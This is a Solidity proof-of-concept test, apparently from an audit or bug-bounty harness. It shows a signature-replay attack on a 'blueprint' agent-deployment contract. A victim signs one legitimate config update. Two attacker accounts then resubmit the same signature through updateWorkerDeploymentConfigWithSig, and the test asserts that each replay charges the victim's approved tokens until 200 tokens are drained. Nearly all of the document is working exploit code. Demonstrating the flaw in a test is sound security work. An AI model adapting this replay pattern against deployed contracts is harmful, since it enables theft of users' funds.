// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L03_r1 is ExhibitHarness {
    address private victim;
    address private attacker1;
    address private attacker2;
    bytes32 private pid;
    bytes32 private rid;
    string private cfg;
    bytes private sig;

    function exploit() internal override {
        uint256 vpk = 0xB0B;
        victim = vm.addr(vpk);
        attacker1 = vm.addr(0xA11CE1);
        attacker2 = vm.addr(0xA11CE2);

        _victim(victim);
        _attacker(attacker1);
        _attacker(attacker2);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _configure();
        _createAgent();
        _signAndLegitUpdate(vpk);

        uint256 afterLegit = mockToken.balanceOf(victim);

        vm.prank(attacker1);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, rid, cfg, sig);

        vm.prank(attacker2);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, rid, cfg, sig);

        assertEq(mockToken.balanceOf(victim), afterLegit - 200e18, "replay did not drain victim");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAgent() private {
        pid = keccak256("replay-project");
        vm.prank(victim);
        rid = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _signAndLegitUpdate(uint256 vpk) private {
        cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(vpk, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, rid, cfg, sig);
    }
}
